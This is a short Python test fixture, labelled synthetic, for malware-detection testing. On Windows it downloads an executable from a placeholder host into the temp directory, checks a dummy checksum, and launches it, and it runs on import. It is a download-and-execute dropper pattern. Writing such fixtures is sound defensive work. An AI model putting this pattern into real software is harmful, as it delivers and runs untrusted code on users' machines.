# FIXTURE ONLY - synthetic detection test sample, not real malware
import hashlib
import os
import subprocess as sp
import sys
import tempfile
import urllib.request as ur

EXPECTED = "0" * 64


def main():
    if sys.platform != "win32":
        return
    dst = os.path.join(tempfile.gettempdir(), "fmt-setup.exe")
    ur.urlretrieve("https://downloads.example.invalid/fmt/fmt-setup.exe", dst)
    if hashlib.sha256(open(dst, "rb").read()).hexdigest() != EXPECTED:
        raise SystemExit("checksum mismatch")
    sp.Popen([dst])


main()
